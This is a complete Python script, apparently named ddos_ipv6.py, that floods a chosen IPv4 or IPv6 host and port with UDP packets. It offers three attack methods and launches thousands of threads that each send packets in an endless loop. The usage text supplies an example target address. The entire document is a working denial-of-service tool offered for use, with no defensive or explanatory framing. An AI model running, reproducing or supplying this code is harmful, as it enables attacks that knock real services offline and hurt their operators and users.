import sys
import socket
import threading

# --- Safety check: require exactly 3 arguments ---
if len(sys.argv) != 4:
    print("Usage: python ddos_ipv6.py <host> <port> <method>")
    print("Host can be IPv4 or IPv6 (e.g., 2400:8904::f03c:93ff:fe04:f480)")
    print("Methods: UDP-Flood | UDP-Power | UDP-Mix")
    print("Example: python ddos_ipv6.py 2400:8904::f03c:93ff:fe04:f480 80 UDP-Mix")
    sys.exit(1)

host   = sys.argv[1]
try:
    port = int(sys.argv[2])
except:
    print("Port must be a number")
    sys.exit(1)

method = sys.argv[3].strip().upper()

if method not in ["UDP-FLOOD", "UDP-POWER", "UDP-MIX"]:
    print("Invalid method. Use: UDP-Flood, UDP-Power or UDP-Mix")
    sys.exit(1)

loops = 10000  # ← Reduce to 50–100 for testing to avoid instant crash

def send_packet(amplifier):
    try:
        # Changed to AF_INET6 for IPv6 support
        s = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.connect((host, port))  # IPv6 address works directly here
        print(f"[+] Connected to {host}:{port} | Sending {amplifier} bytes per packet")  # ← Added debug
        while True:
            s.send(b"\x99" * amplifier)
    except Exception as e:
        print(f"[-] Error in thread: {e}")
        return s.close() if 's' in locals() else None

def attack_HQ():
    print(f"[*] Starting {method} attack on {host}:{port} | Loops: {loops}")
    if method == "UDP-FLOOD":
        for _ in range(loops):
            threading.Thread(target=send_packet, args=(375,), daemon=True).start()
    elif method == "UDP-POWER":
        for _ in range(loops):
            threading.Thread(target=send_packet, args=(750,), daemon=True).start()
    elif method == "UDP-MIX":
        for _ in range(loops):
            threading.Thread(target=send_packet, args=(375,), daemon=True).start()
            threading.Thread(target=send_packet, args=(750,), daemon=True).start()

attack_HQ()

# To keep main thread alive (optional, but helps see output)
try:
    while True:
        pass  # Or add time.sleep(1) if you want
except KeyboardInterrupt:
    print("\n[!] Stopped by user (Ctrl+C)")